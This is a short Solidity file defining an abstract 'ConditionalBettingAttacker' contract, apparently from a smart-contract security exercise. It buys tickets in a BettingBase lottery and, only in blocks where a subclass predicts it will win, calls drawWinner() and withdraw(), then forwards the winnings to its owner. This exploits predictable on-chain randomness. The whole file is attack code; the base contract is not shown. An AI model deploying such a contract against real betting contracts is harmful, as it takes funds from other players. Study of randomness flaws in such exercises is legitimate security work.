// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {BettingBase} from "./BettingBase.sol";

abstract contract ConditionalBettingAttacker {
    BettingBase public immutable target;
    address public immutable owner;

    constructor(BettingBase target_) {
        target = target_;
        owner = msg.sender;
    }

    function buyTicket() external payable {
        target.enter{value: msg.value}();
    }

    function predictedWinner() public view virtual returns (address);

    function attack() external {
        require(msg.sender == owner, "Not owner");
        require(predictedWinner() == address(this), "Not a winning block");

        target.drawWinner();
        target.withdraw();

        (bool success,) = owner.call{value: address(this).balance}("");
        require(success, "Transfer failed");
    }

    receive() external payable {}
}
